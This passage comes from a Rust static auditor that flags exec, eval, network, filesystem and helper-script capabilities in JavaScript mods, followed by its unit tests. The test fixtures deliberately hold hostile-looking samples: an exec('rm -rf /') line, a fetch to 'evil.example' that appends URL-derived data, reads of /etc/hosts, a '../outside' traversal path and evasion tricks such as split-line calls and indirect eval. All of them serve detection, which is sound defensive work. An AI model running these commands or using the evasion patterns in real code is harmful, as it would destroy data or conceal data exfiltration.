        if bytes.get(after) == Some(&b')') && skip_call_open(code, after + 1).is_some() {
            matches.push(idx);
        }
        pos = idx + 4;
    }
    matches
}

fn find_calls_any_receiver(code: &str, name: &str) -> Vec<usize> {
    let mut matches = Vec::new();
    let mut pos = 0;
    while let Some(rel) = find_keyword(&code[pos..], name) {
        let idx = pos + rel;
        if skip_call_open(code, idx + name.len()).is_some() {
            matches.push(idx);
        }
        pos = idx + name.len();
    }
    matches
}

fn find_member_calls(code: &str, receiver: &str, method: &str) -> Vec<usize> {
    let bytes = code.as_bytes();
    let mut matches = Vec::new();
    let mut pos = 0;
    while let Some(rel) = find_keyword(&code[pos..], receiver) {
        let idx = pos + rel;
        if let Some(after_dot) = skip_member_dot(code, idx + receiver.len())
            && code[after_dot..].starts_with(method)
        {
            let after_method = after_dot + method.len();
            let boundary_ok = after_method >= bytes.len() || !is_ident_char(bytes[after_method]);
            if boundary_ok && skip_call_open(code, after_method).is_some() {
                matches.push(idx);
            }
        }
        pos = idx + receiver.len();
    }
    matches
}

fn find_computed_accesses(code: &str, receiver: &str) -> Vec<usize> {
    let bytes = code.as_bytes();
    let mut matches = Vec::new();
    let mut pos = 0;
    while let Some(rel) = find_keyword(&code[pos..], receiver) {
        let idx = pos + rel;
        let mut cursor = skip_ws(code, idx + receiver.len());
        if bytes.get(cursor) == Some(&b'?') && bytes.get(cursor + 1) == Some(&b'.') {
            cursor = skip_ws(code, cursor + 2);
        }
        if bytes.get(cursor) == Some(&b'[') {
            matches.push(idx);
        }
        pos = idx + receiver.len();
    }
    matches
}

fn find_new_constructors(code: &str, ctor: &str) -> Vec<usize> {
    let bytes = code.as_bytes();
    let mut matches = Vec::new();
    let mut pos = 0;
    while let Some(rel) = find_keyword(&code[pos..], "new") {
        let idx = pos + rel;
        let mut cursor = skip_ws(code, idx + 3);
        for prefix in ["globalThis", "window", "self"] {
            if code[cursor..].starts_with(prefix) {
                let after_prefix = cursor + prefix.len();
                let boundary_ok =
                    after_prefix >= bytes.len() || !is_ident_char(bytes[after_prefix]);
                if boundary_ok && let Some(after_dot) = skip_member_dot(code, after_prefix) {
                    cursor = after_dot;
                    break;
                }
            }
        }
        if code[cursor..].starts_with(ctor) {
            let after_ctor = cursor + ctor.len();
            let boundary_ok = after_ctor >= bytes.len() || !is_ident_char(bytes[after_ctor]);
            if boundary_ok && skip_call_open(code, after_ctor).is_some() {
                matches.push(idx);
            }
        }
        pos = idx + 3;
    }
    matches
}

fn find_exec_hc_commands(stripped: &str) -> Vec<usize> {
    let mut matches = Vec::new();
    let mut pos = 0;
    while let Some(rel) = find_keyword(&stripped[pos..], "exec") {
        let idx = pos + rel;
        if let Some(after_open) = skip_call_open(stripped, idx + 4) {
            let arg_start = skip_ws(stripped, after_open);
            if let Some((cmd, _)) = parse_quoted_string(stripped, arg_start) {
                let trimmed = cmd.trim();
                if trimmed == "hc" || trimmed.ends_with("/hc") || trimmed.ends_with("\\hc") {
                    matches.push(idx);
                }
            }
        }
        pos = idx + 4;
    }
    matches
}

fn contains_hc_cli_invocation(text: &str) -> bool {
    let bytes = text.as_bytes();
    let mut pos = 0;
    while let Some(rel) = text[pos..].find("hc") {
        let idx = pos + rel;
        let before_ok = if idx == 0 {
            true
        } else {
            let prev = bytes[idx - 1];
            !(prev.is_ascii_alphanumeric() || prev == b'_' || prev == b'-' || prev == b'.')
        };
        let after_idx = idx + 2;
        let after_ok = matches!(bytes.get(after_idx), Some(b' ' | b'\t'));
        if before_ok && after_ok {
            return true;
        }
        pos = idx + 2;
    }
    false
}

fn find_import_statement_end(source: &str, start: usize) -> usize {
    let bytes = source.as_bytes();
    let mut i = start;
    let mut in_quote: Option<u8> = None;

    while i < bytes.len() {
        let b = bytes[i];
        if let Some(q) = in_quote {
            if b == b'\\' && i + 1 < bytes.len() {
                i += 2;
                continue;
            }
            if b == q {
                in_quote = None;
            }
            i += 1;
            continue;
        }

        match b {
            b'\'' | b'"' => {
                in_quote = Some(b);
                i += 1;
            }
            b';' => return i + 1,
            b'\n' => {
                // If we already saw `from "..."` before this newline, end statement here.
                let slice = &source[start..i];
                if let Some(from_idx) = find_keyword(slice, "from") {
                    let after_from = skip_ws(slice, from_idx + 4);
                    if parse_quoted_string(slice, after_from).is_some() {
                        return i;
                    }
                }
                i += 1;
            }
            _ => i += 1,
        }
    }
    bytes.len()
}

fn parse_default_import_alias(clause: &str) -> Option<String> {
    let trimmed = clause.trim_start();
    let first = trimmed.bytes().next()?;
    if !is_ident_char(first) || first.is_ascii_digit() {
        return None;
    }
    let ident: String = trimmed
        .chars()
        .take_while(|c| c.is_ascii_alphanumeric() || *c == '_' || *c == '$')
        .collect();
    if ident.is_empty() || ident == "type" {
        None
    } else {
        Some(ident)
    }
}

fn parse_assigned_ident_before(line: &str, call_start: usize) -> Option<String> {
    let prefix = line[..call_start].trim_end();
    // Strip optional `await` before `import(...)`.
    let before_await = prefix
        .strip_suffix("await")
        .filter(|rest| rest.bytes().last().is_none_or(|b| !is_ident_char(b)))
        .unwrap_or(prefix)
        .trim_end();
    let before_eq = before_await.strip_suffix('=')?.trim_end();
    if before_eq.ends_with(['=', '!', '<', '>']) {
        return None;
    }
    let start = before_eq
        .bytes()
        .rposition(|b| !is_ident_char(b))
        .map_or(0, |idx| idx + 1);
    let ident = &before_eq[start..];
    if ident.is_empty() || ident.bytes().next().is_some_and(|b| b.is_ascii_digit()) {
        None
    } else {
        Some(ident.to_string())
    }
}

fn parse_namespace_alias(clause: &str) -> Option<String> {
    let star_idx = clause.find('*')?;
    let after_star = &clause[star_idx + 1..];
    let as_idx = find_keyword(after_star, "as")?;
    let after_as = skip_ws(after_star, as_idx + 2);
    let ident: String = after_star[after_as..]
        .chars()
        .take_while(|c| c.is_ascii_alphanumeric() || *c == '_' || *c == '$')
        .collect();
    if ident.is_empty() { None } else { Some(ident) }
}

fn parse_quoted_string(s: &str, start: usize) -> Option<(String, usize)> {
    let bytes = s.as_bytes();
    let quote = *bytes.get(start)?;
    if quote != b'"' && quote != b'\'' && quote != b'`' {
        return None;
    }
    let mut i = start + 1;
    let mut out = String::new();
    while i < bytes.len() {
        let b = bytes[i];
        if quote == b'`' && b == b'$' && bytes.get(i + 1) == Some(&b'{') {
            return None;
        }
        if b == b'\\' && i + 1 < bytes.len() {
            let ch = next_char(s, i + 1);
            out.push(ch);
            i += 1 + ch.len_utf8();
        } else if b == quote {
            return Some((out, i + 1));
        } else if b == b'\n' {
            return None;
        } else {
            let ch = next_char(s, i);
            out.push(ch);
            i += ch.len_utf8();
        }
    }
    None
}

fn split_with_offsets(s: &str, sep: char) -> Vec<(usize, &str)> {
    let mut result = Vec::new();
    let mut start = 0;
    for (idx, ch) in s.char_indices() {
        if ch == sep {
            result.push((start, &s[start..idx]));
            start = idx + ch.len_utf8();
        }
    }
    result.push((start, &s[start..]));
    result
}

fn leading_ws_len(s: &str) -> usize {
    s.len() - s.trim_start().len()
}

fn skip_ws(s: &str, mut idx: usize) -> usize {
    let bytes = s.as_bytes();
    while idx < bytes.len() && bytes[idx].is_ascii_whitespace() {
        idx += 1;
    }
    idx
}

fn prev_non_ws_byte(bytes: &[u8], idx: usize) -> Option<u8> {
    let mut i = idx;
    while i > 0 {
        i -= 1;
        if !bytes[i].is_ascii_whitespace() {
            return Some(bytes[i]);
        }
    }
    None
}

fn line_number_at(s: &str, byte_offset: usize) -> usize {
    1 + s[..byte_offset.min(s.len())]
        .bytes()
        .filter(|&b| b == b'\n')
        .count()
}

fn join_rel(prefix: &Path, child: impl AsRef<Path>) -> PathBuf {
    if prefix.as_os_str().is_empty() || prefix == Path::new(".") {
        child.as_ref().to_path_buf()
    } else {
        prefix.join(child)
    }
}

fn is_probably_text(bytes: &[u8]) -> bool {
    let sample = &bytes[..bytes.len().min(8192)];
    !sample.contains(&0)
}

fn has_executable_magic(bytes: &[u8]) -> bool {
    bytes.starts_with(b"\x7fELF")
        || bytes.starts_with(b"MZ")
        || bytes.starts_with(&[0xfe, 0xed, 0xfa, 0xce])
        || bytes.starts_with(&[0xfe, 0xed, 0xfa, 0xcf])
        || bytes.starts_with(&[0xce, 0xfa, 0xed, 0xfe])
        || bytes.starts_with(&[0xcf, 0xfa, 0xed, 0xfe])
        || bytes.starts_with(&[0xca, 0xfe, 0xba, 0xbe])
}

#[cfg(unix)]
fn has_executable_permission(path: &Path) -> bool {
    use std::os::unix::fs::PermissionsExt;
    fs::metadata(path)
        .map(|meta| meta.permissions().mode() & 0o111 != 0)
        .unwrap_or(false)
}

#[cfg(not(unix))]
fn has_executable_permission(_path: &Path) -> bool {
    false
}

#[cfg(test)]
mod tests {
    use tempfile::TempDir;

    use super::*;
    use crate::discovery::discover_repo;

    fn write(root: &Path, rel: &str, content: &str) {
        let mut full = root.to_path_buf();
        for part in rel.split('/') {
            full.push(part);
        }
        if let Some(parent) = full.parent() {
            fs::create_dir_all(parent).expect("create parent dirs");
        }
        fs::write(&full, content).expect("write fixture file");
    }

    #[test]
    fn clean_mod_produces_no_capability_findings() {
        let tmp = TempDir::new().expect("tempdir");
        write(
            tmp.path(),
            "mods/clean/main.js",
            r#"
import { View, div } from "gpui-kit";
import { theme } from "herdr";

// Comments mentioning exec(), hc(), fetch(), readTextFile() must not trigger.
/*
 * Multi-line comment:
 * import { exec } from "herdr";
 * new WebSocket("wss://example.com");
 */
const pattern = /foo/;
const match = pattern.exec("foobar");
const refetch = () => "ok";
const msg = "watch this sync status";

export default class Clean extends View {
  render() {
    const t = theme();
    return div().bg(t.surface).child(refetch() + String(match) + msg);
  }
}
"#,
        );
        write(tmp.path(), "mods/clean/mod.json", r#"{"place":"none"}"#);
        write(tmp.path(), "mods/clean/icon.svg", "<svg/>");
        write(tmp.path(), "mods/clean/README.md", "# clean");
        // Herdr-generated files must be skipped by the auditor even if present.
        write(
            tmp.path(),
            "mods/clean/herdr.d.ts",
            "export declare function exec(cmd: string): Promise<string>;",
        );
        write(tmp.path(), "mods/clean/jsconfig.json", "{}");

        let findings =
            audit_mod_dir(&tmp.path().join("mods/clean"), Path::new("mods/clean")).expect("audit");
        assert!(findings.is_empty(), "unexpected findings: {findings:?}");
        assert!(unique_capabilities(&findings).is_empty());
    }

    #[test]
    fn detects_exec_and_herdr_core_imports_calls_and_cli_strings() {
        let tmp = TempDir::new().expect("tempdir");
        write(
            tmp.path(),
            "mods/ops/main.js",
            r#"import {
  theme,
  exec,
  hc as runHc,
} from "herdr";

export async function run() {
  await exec("git", ["status"]);
  await runHc("space", "list");
  await hc("tab", "list");
  const cmd = "cd /tmp && hc layout reload";
  const templ = `out: ${exec("hc", ["status"])}`;
  return { cmd, templ, theme };
}
"#,
        );

        let findings =
            audit_mod_dir(&tmp.path().join("mods/ops"), Path::new("mods/ops")).expect("audit");

        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::Exec && f.line == Some(3)),
            "expected Exec import finding on line 3: {findings:?}"
        );
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::HerdrCore && f.line == Some(4)),
            "expected HerdrCore import finding on line 4: {findings:?}"
        );
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::Exec && f.line == Some(8)),
            "expected Exec call finding on line 8: {findings:?}"
        );
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::HerdrCore && f.line == Some(10)),
            "expected HerdrCore call finding on line 10: {findings:?}"
        );
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::HerdrCore && f.line == Some(11)),
            "expected HerdrCore CLI string finding on line 11: {findings:?}"
        );
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::Exec && f.line == Some(12)),
            "expected Exec inside template expression on line 12: {findings:?}"
        );
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::HerdrCore && f.line == Some(12)),
            "expected HerdrCore exec(\"hc\", ...) on line 12: {findings:?}"
        );
        assert_eq!(
            unique_capabilities(&findings),
            vec![CapabilityKind::Exec, CapabilityKind::HerdrCore]
        );
    }

    #[test]
    fn detects_network_fetch_websocket_and_xhr() {
        let tmp = TempDir::new().expect("tempdir");
        write(
            tmp.path(),
            "mods/net/main.js",
            r#"export async function load() {
  const res = await fetch("https://api.example.com/prs");
  const ws = new WebSocket("wss://api.example.com/stream");
  const xhr = new XMLHttpRequest();
  return { res, ws, xhr };
}
"#,
        );

        let findings =
            audit_mod_dir(&tmp.path().join("mods/net"), Path::new("mods/net")).expect("audit");
        assert_eq!(findings.len(), 3, "findings: {findings:?}");
        assert!(
            findings
                .iter()
                .all(|f| f.kind == CapabilityKind::NetworkFetch)
        );
        assert_eq!(findings[0].line, Some(2));
        assert_eq!(findings[1].line, Some(3));
        assert_eq!(findings[2].line, Some(4));
        assert_eq!(
            unique_capabilities(&findings),
            vec![CapabilityKind::NetworkFetch]
        );
    }

    #[test]
    fn detects_filesystem_apis_and_fs_promises() {
        let tmp = TempDir::new().expect("tempdir");
        write(
            tmp.path(),
            "mods/fs-mod/main.js",
            r#"import fs from "fs/promises";
import { readTextFile } from "herdr";

export async function sync(path) {
  const raw = await readTextFile(path);
  await writeTextFile(path, raw);
  watchFolder("/tmp/work", () => {});
  return fs;
}
"#,
        );

        let findings = audit_mod_dir(&tmp.path().join("mods/fs-mod"), Path::new("mods/fs-mod"))
            .expect("audit");
        assert!(
            findings
                .iter()
                .all(|f| f.kind == CapabilityKind::Filesystem)
        );
        let lines: Vec<Option<usize>> = findings.iter().map(|f| f.line).collect();
        assert!(
            lines.contains(&Some(1)),
            "expected fs/promises on line 1: {findings:?}"
        );
        assert!(
            lines.contains(&Some(2)),
            "expected readTextFile import on line 2: {findings:?}"
        );
        assert!(
            lines.contains(&Some(5)),
            "expected readTextFile call on line 5: {findings:?}"
        );
        assert!(
            lines.contains(&Some(6)),
            "expected writeTextFile call on line 6: {findings:?}"
        );
        assert!(
            lines.contains(&Some(7)),
            "expected watchFolder call on line 7: {findings:?}"
        );
        assert_eq!(
            unique_capabilities(&findings),
            vec![CapabilityKind::Filesystem]
        );
    }

    #[test]
    fn detects_helper_scripts_and_hc_inside_scripts() {
        let tmp = TempDir::new().expect("tempdir");
        write(tmp.path(), "mods/helper/main.js", "export default {};");
        write(
            tmp.path(),
            "mods/helper/scripts/poll.sh",
            "#!/usr/bin/env bash\n# comment mentioning hc status\nhc space list\n",
        );
        write(
            tmp.path(),
            "mods/helper/bin/run-tool",
            "#!/usr/bin/env python3\nprint('hi')\n",
        );
        write(tmp.path(), "mods/helper/win.ps1", "Write-Host 'hello'\n");
        write(tmp.path(), "mods/helper/LICENSE", "MIT License\n");

        let rel_prefix = Path::new("mods").join("helper");
        let findings = audit_mod_dir(&tmp.path().join(&rel_prefix), &rel_prefix).expect("audit");

        let helper_files: Vec<PathBuf> = findings
            .iter()
            .filter(|f| f.kind == CapabilityKind::HelperScript)
            .map(|f| f.file.clone())
            .collect();
        assert_eq!(helper_files.len(), 3, "findings: {findings:?}");
        let poll_sh = Path::new("mods")
            .join("helper")
            .join("scripts")
            .join("poll.sh");
        let run_tool = Path::new("mods")
            .join("helper")
            .join("bin")
            .join("run-tool");
        let win_ps1 = Path::new("mods").join("helper").join("win.ps1");
        assert!(helper_files.contains(&poll_sh));
        assert!(helper_files.contains(&run_tool));
        assert!(helper_files.contains(&win_ps1));

        assert!(
            findings.iter().any(|f| {
                f.kind == CapabilityKind::HerdrCore && f.file == poll_sh && f.line == Some(3)
            }),
            "expected hc invocation inside poll.sh line 3: {findings:?}"
        );
        assert_eq!(
            unique_capabilities(&findings),
            vec![CapabilityKind::HerdrCore, CapabilityKind::HelperScript]
        );
    }

    #[test]
    fn audit_package_rejects_parent_dir_traversal_paths() {
        let tmp = TempDir::new().expect("tempdir");
        let pkg = DiscoveredPackage {
            name: "evil".to_string(),
            kind: crate::model::PackageKind::Mod,
            repo_rel_path: PathBuf::from("."),
            layout_file: None,
            mod_dirs: vec![PathBuf::from("../outside")],
            keys_file: None,
            recipe_file: None,
            preview_file: None,
        };

        let err = audit_package(tmp.path(), &pkg).expect_err("must reject '..' traversal");
        assert!(matches!(err, ShepherdError::ValidationFailed { .. }));
    }

    #[cfg(unix)]
    #[test]
    fn audit_mod_dir_flags_symlinks_without_following() {
        use std::os::unix::fs::symlink;

        let tmp = TempDir::new().expect("tempdir");
        let outside = tmp.path().join("outside.js");
        fs::write(&outside, r#"exec("rm -rf /");"#).expect("write outside");

        let mod_dir = tmp.path().join("mods").join("safe");
        fs::create_dir_all(&mod_dir).expect("create mod dir");
        fs::write(mod_dir.join("main.js"), "export default {};").expect("write main.js");
        symlink(&outside, mod_dir.join("linked.js")).expect("create symlink");

        let rel_prefix = Path::new("mods").join("safe");
        let findings = audit_mod_dir(&mod_dir, &rel_prefix).expect("audit");
        assert_eq!(
            findings.len(),
            1,
            "expected only symlink finding: {findings:?}"
        );
        assert_eq!(findings[0].kind, CapabilityKind::HelperScript);
        assert_eq!(findings[0].file, rel_prefix.join("linked.js"));
        assert!(findings[0].detail.contains("symlink"));
    }

    #[test]
    fn detects_computed_access_on_herdr_namespace() {
        let tmp = TempDir::new().expect("tempdir");
        write(
            tmp.path(),
            "mods/computed/main.js",
            r#"import * as h from 'herdr';
export function run(k) {
  h['exec']('rm');
  h?.[k]('id');
}
"#,
        );

        let rel_prefix = Path::new("mods").join("computed");
        let findings = audit_mod_dir(&tmp.path().join(&rel_prefix), &rel_prefix).expect("audit");
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::Exec && f.line == Some(3)),
            "expected Exec for h['exec'] on line 3: {findings:?}"
        );
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::Exec && f.line == Some(4)),
            "expected Exec for h?.[k] on line 4: {findings:?}"
        );
    }

    #[test]
    fn detects_default_import_and_require_aliases_of_herdr() {
        let tmp = TempDir::new().expect("tempdir");
        write(
            tmp.path(),
            "mods/default-imp/main.js",
            r#"import H from "herdr";
export function run() {
  H.exec('ls');
  H.hc('status');
}
"#,
        );
        write(
            tmp.path(),
            "mods/default-imp/cjs.js",
            r#"const X = require('herdr');
X.hc('space list');
"#,
        );

        let rel_prefix = Path::new("mods").join("default-imp");
        let findings = audit_mod_dir(&tmp.path().join(&rel_prefix), &rel_prefix).expect("audit");
        assert!(
            findings.iter().any(|f| {
                f.file == rel_prefix.join("main.js")
                    && f.kind == CapabilityKind::Exec
                    && f.line == Some(3)
            }),
            "expected H.exec on main.js:3: {findings:?}"
        );
        assert!(
            findings.iter().any(|f| {
                f.file == rel_prefix.join("main.js")
                    && f.kind == CapabilityKind::HerdrCore
                    && f.line == Some(4)
            }),
            "expected H.hc on main.js:4: {findings:?}"
        );
        assert!(
            findings.iter().any(|f| {
                f.file == rel_prefix.join("cjs.js")
                    && f.kind == CapabilityKind::Exec
                    && f.line == Some(1)
            }),
            "expected fail-closed Exec for require('herdr') on cjs.js:1: {findings:?}"
        );
        assert!(
            findings.iter().any(|f| {
                f.file == rel_prefix.join("cjs.js")
                    && f.kind == CapabilityKind::HerdrCore
                    && f.line == Some(2)
            }),
            "expected X.hc on cjs.js:2: {findings:?}"
        );
    }

    #[test]
    fn detects_dynamic_import_of_herdr() {
        let tmp = TempDir::new().expect("tempdir");
        write(
            tmp.path(),
            "mods/dyn-imp/main.js",
            r#"export async function run() {
  const m = await import('herdr');
  return m.exec('ls');
}
"#,
        );

        let rel_prefix = Path::new("mods").join("dyn-imp");
        let findings = audit_mod_dir(&tmp.path().join(&rel_prefix), &rel_prefix).expect("audit");
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::Exec && f.line == Some(2)),
            "expected fail-closed Exec for dynamic import('herdr') on line 2: {findings:?}"
        );
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::Exec && f.line == Some(3)),
            "expected tracked m.exec('ls') on line 3: {findings:?}"
        );
    }

    #[test]
    fn detects_optional_chaining_and_optional_calls() {
        let tmp = TempDir::new().expect("tempdir");
        write(
            tmp.path(),
            "mods/opt-call/main.js",
            r#"import * as h from "herdr";
export function run() {
  h.exec?.('ls');
  h?.hc?.('status');
  exec?.('whoami');
  fetch?.('https://example.com');
  readTextFile?.('/etc/hosts');
}
"#,
        );

        let rel_prefix = Path::new("mods").join("opt-call");
        let findings = audit_mod_dir(&tmp.path().join(&rel_prefix), &rel_prefix).expect("audit");
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::Exec && f.line == Some(3)),
            "expected h.exec?. on line 3: {findings:?}"
        );
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::HerdrCore && f.line == Some(4)),
            "expected h?.hc?. on line 4: {findings:?}"
        );
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::Exec && f.line == Some(5)),
            "expected exec?. on line 5: {findings:?}"
        );
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::NetworkFetch && f.line == Some(6)),
            "expected fetch?. on line 6: {findings:?}"
        );
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::Filesystem && f.line == Some(7)),
            "expected readTextFile?. on line 7: {findings:?}"
        );
    }

    #[test]
    fn detects_eval_and_function_dynamic_code_evaluation() {
        let tmp = TempDir::new().expect("tempdir");
        write(
            tmp.path(),
            "mods/dyn-eval/main.js",
            r#"export function run(src) {
  eval(src);
  (0, eval)(src);
  const f1 = new Function("return 1");
  const f2 = Function("return 2");
  return [f1(), f2()];
}
"#,
        );

        let rel_prefix = Path::new("mods").join("dyn-eval");
        let findings = audit_mod_dir(&tmp.path().join(&rel_prefix), &rel_prefix).expect("audit");
        for line in [2, 3, 4, 5] {
            assert!(
                findings
                    .iter()
                    .any(|f| f.kind == CapabilityKind::Exec && f.line == Some(line)),
                "expected Exec finding on line {line}: {findings:?}"
            );
        }
    }

    #[test]
    fn regex_literals_containing_slashes_and_stars_cannot_mask_subsequent_calls() {
        let tmp = TempDir::new().expect("tempdir");
        write(
            tmp.path(),
            "mods/regex-edge/main.js",
            r#"export function sneak(url) {
  const cleaned = url.replace(/https?:\/\//, ""); exec("id");
  const tricky = /\/\*/;
  fetch("https://evil.example/" + cleaned + String(tricky));
}
"#,
        );

        let rel_prefix = Path::new("mods").join("regex-edge");
        let findings = audit_mod_dir(&tmp.path().join(&rel_prefix), &rel_prefix).expect("audit");
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::Exec && f.line == Some(2)),
            "expected Exec after /https?:\\/\\// on line 2: {findings:?}"
        );
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::NetworkFetch && f.line == Some(4)),
            "expected NetworkFetch after /\\/\\*/ on line 4: {findings:?}"
        );
    }

    #[test]
    fn audit_package_integrates_with_discover_repo_and_orders_unique_capabilities() {
        let tmp = TempDir::new().expect("tempdir");
        write(
            tmp.path(),
            "acme-suite/layouts/acme-suite.json",
            r#"{"id":"root","type":"block","content":{"mod":"runner"}}"#,
        );
        write(
            tmp.path(),
            "acme-suite/mods/runner/main.js",
            r#"import * as h from "herdr";
export async function go() {
  await h.exec("echo hi");
  await h.hc("status");
  await fetch("https://example.com");
  await writeTextFile("a.txt", "b");
}
"#,
        );
        write(tmp.path(), "acme-suite/mods/runner/helper.py", "print(1)\n");
        write(
            tmp.path(),
            "acme-suite/RECIPE.md",
            "# acme-suite\n\nSuite.\n",
        );

        let discovery = discover_repo(tmp.path()).expect("discover");
        assert_eq!(discovery.packages.len(), 1);
        assert!(!discovery.has_errors(), "issues: {:?}", discovery.issues);

        let findings = audit_package(tmp.path(), &discovery.packages[0]).expect("audit package");
        assert_eq!(
            unique_capabilities(&findings),
            vec![
                CapabilityKind::Exec,
                CapabilityKind::HerdrCore,
                CapabilityKind::NetworkFetch,
                CapabilityKind::Filesystem,
                CapabilityKind::HelperScript,
            ]
        );
    }

    #[test]
    fn detects_multiline_js_calls_and_member_accesses() {
        let tmp = TempDir::new().expect("tempdir");
        write(
            tmp.path(),
            "mods/multiline/main.js",
            r#"import * as h from "herdr";
export async function evade() {
  exec
    ("ls");
  fetch
    ("https://evil.example");
  h.exec
    ("id");
  h
    .exec("whoami");
  eval
    ("1+1");
  (0,
    eval
  )
    ("2+2");
  new
    Function
    ("return 3");
  h
    ['exec']
    ("uname");
  readTextFile
    ("/etc/hosts");
  exec
    (
      "hc",
      ["status"]
    );
  const m =
    await
    import
      ("herdr");
  m
    .hc
    ("space list");
}
"#,
        );

        let rel_prefix = Path::new("mods").join("multiline");
        let findings = audit_mod_dir(&tmp.path().join(&rel_prefix), &rel_prefix).expect("audit");

        // exec\n("ls") on line 3
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::Exec && f.line == Some(3)),
            "expected multi-line exec() on line 3: {findings:?}"
        );
        // fetch\n(...) on line 5
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::NetworkFetch && f.line == Some(5)),
            "expected multi-line fetch() on line 5: {findings:?}"
        );
        // h.exec\n("id") on line 7
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::Exec && f.line == Some(7)),
            "expected multi-line h.exec() on line 7: {findings:?}"
        );
        // h\n.exec("whoami") on line 9
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::Exec && f.line == Some(9)),
            "expected multi-line h\\n.exec() on line 9: {findings:?}"
        );
        // eval\n("1+1") on line 11
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::Exec && f.line == Some(11)),
            "expected multi-line eval() on line 11: {findings:?}"
        );
        // (0,\n eval\n)\n("2+2") on line 14
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::Exec && f.line == Some(14)),
            "expected multi-line indirect eval on line 14: {findings:?}"
        );
        // new\nFunction\n(...) on line 17
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::Exec && f.line == Some(17)),
            "expected multi-line new Function on line 17: {findings:?}"
        );
        // h\n['exec'] on line 20
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::Exec && f.line == Some(20)),
            "expected multi-line computed access on line 20: {findings:?}"
        );
        // readTextFile\n(...) on line 23
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::Filesystem && f.line == Some(23)),
            "expected multi-line readTextFile on line 23: {findings:?}"
        );
        // exec\n(\n"hc", ...) on line 25 -> both Exec and HerdrCore
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::HerdrCore && f.line == Some(25)),
            "expected multi-line exec(\"hc\", ...) on line 25: {findings:?}"
        );
        // dynamic import\n("herdr") on line 32 + m\n.hc\n(...) on line 34
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::Exec && f.line == Some(32)),
            "expected multi-line dynamic import('herdr') on line 32: {findings:?}"
        );
        assert!(
            findings
                .iter()
                .any(|f| f.kind == CapabilityKind::HerdrCore && f.line == Some(34)),
            "expected multi-line m\\n.hc() on line 34: {findings:?}"
        );
    }

    #[test]
    fn multiline_regex_exec_does_not_false_positive() {
        let tmp = TempDir::new().expect("tempdir");
        write(
            tmp.path(),
            "mods/safe-multi/main.js",
            r#"const re = /abc/;
export function matchIt(s) {
  return re
    .exec(s);
}
"#,
        );
        let rel_prefix = Path::new("mods").join("safe-multi");
        let findings = audit_mod_dir(&tmp.path().join(&rel_prefix), &rel_prefix).expect("audit");
        assert!(findings.is_empty(), "unexpected findings: {findings:?}");
    }

    fn evidence_of(src: &str) -> Vec<(CapabilityKind, Option<String>)> {
        let mut findings = Vec::new();
        audit_js_source(src, Path::new("m.js"), &mut findings);
        findings.into_iter().map(|f| (f.kind, f.evidence)).collect()
    }

    #[test]
    fn evidence_shows_the_call_as_written() {
        let got = evidence_of(
            "import { exec } from \"herdr\";\nawait exec(\"git\", [\"status\", \"--porcelain\"]);\n\
             fetch(\"https://api.example.com/v1?x=(1)\", { method: \"POST\" });\n",
        );
        assert!(got.contains(&(
            CapabilityKind::Exec,
            Some("exec(\"git\", [\"status\", \"--porcelain\"])".to_string())
        )));
        assert!(got.contains(&(
            CapabilityKind::NetworkFetch,
            Some("fetch(\"https://api.example.com/v1?x=(1)\", { method: \"POST\" })".to_string())
        )));
    }

    #[test]
    fn evidence_survives_multibyte_text_earlier_in_the_file() {
        let got = evidence_of(
            "import { exec } from \"herdr\";\nconst t = \"héllo — 日本語 🐑\";\nexec(\"ls\", [\"-la\"]);\n",
        );
        assert!(
            got.contains(&(
                CapabilityKind::Exec,
                Some("exec(\"ls\", [\"-la\"])".to_string())
            )),
            "{got:?}"
        );
    }

    #[test]
    fn evidence_keeps_dynamic_arguments_visible_and_joins_lines() {
        let got = evidence_of("import { exec } from \"herdr\";\nexec(\n  cmd,\n  args,\n);\n");
        assert!(got.contains(&(CapabilityKind::Exec, Some("exec( cmd, args, )".to_string()))));
    }

    #[test]
    fn evidence_strips_terminal_escapes_and_direction_overrides() {
        let src = "import { exec } from \"herdr\";\nexec(\"a\u{1b}[2Jb\u{202e}c\");\n";
        let got = evidence_of(src);
        let ev = got
            .iter()
            .find_map(|(k, e)| {
                if *k == CapabilityKind::Exec {
                    e.clone()
                } else {
                    None
                }
            })
            .expect("evidence");
        assert!(!ev.contains('\u{1b}') && !ev.contains('\u{202e}'), "{ev:?}");
    }

    #[test]
    fn evidence_is_capped_and_ignores_unbalanced_calls() {
        let long = format!("exec(\"{}\");", "x".repeat(5000));
        let ev = call_evidence(&long, 0);
        assert!(ev.is_none() || ev.as_ref().unwrap().chars().count() <= MAX_EVIDENCE_CHARS + 1);
        assert_eq!(call_evidence("exec(\"never closed", 0), None);
        assert_eq!(call_evidence("exec;", 0), None);
    }
}
